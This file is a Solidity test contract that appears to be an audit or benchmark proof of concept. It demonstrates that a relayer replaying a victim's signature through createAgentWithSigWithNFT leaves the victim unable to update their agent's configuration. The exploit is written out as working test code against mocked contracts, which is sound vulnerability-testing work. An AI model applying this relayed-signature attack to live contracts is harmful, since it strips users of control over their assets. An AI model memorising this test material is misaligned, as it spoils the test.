// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_293_L08_r1 is ExhibitHarness {
    MockERC721 nft;
    address signer;
    address relayer = address(0xB0B);
    uint256 constant PK = 0xA11CE;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        signer = vm.addr(PK);
        _attacker(relayer);
        _victim(signer);
        _protocol(address(blueprint));

        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addPaymentAddress(address(mockToken));

        nft.mint(signer, 1);
        nft.mint(signer, 2);

        // Probe 1: legitimate user creates agent via createAgentWithNFT and updates config
        bytes32 pid1 = keccak256("p1");
        vm.prank(signer);
        bytes32 req1 = blueprint.createAgentWithNFT(pid1, "prop1", workerAddress, "url1", 1);
        vm.prank(signer);
        bool okBefore = _probe(
            "updateConfig",
            address(blueprint),
            abi.encodeCall(blueprint.updateWorkerDeploymentConfig, (address(mockToken), pid1, req1, "cfg1"))
        );
        assertTrue(okBefore, "before should succeed");

        // Attack: relayer submits createAgentWithSigWithNFT using signer's signature
        bytes32 pid2 = keccak256("p2");
        bytes memory sig;
        {
            bytes32 digest = blueprint.getRequestDeploymentDigest(pid2, "prop2", "url2");
            (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
            sig = abi.encodePacked(r, s, v);
        }
        vm.prank(relayer);
        bytes32 req2 = blueprint.createAgentWithSigWithNFT(pid2, "prop2", workerAddress, "url2", sig, 2);

        // Probe 2: signer tries to update config for req2 (should revert if ownership omitted)
        vm.prank(signer);
        bool okAfter = _probe(
            "updateConfig",
            address(blueprint),
            abi.encodeCall(blueprint.updateWorkerDeploymentConfig, (address(mockToken), pid2, req2, "cfg2"))
        );
        assertFalse(okAfter, "after should revert");
    }
}
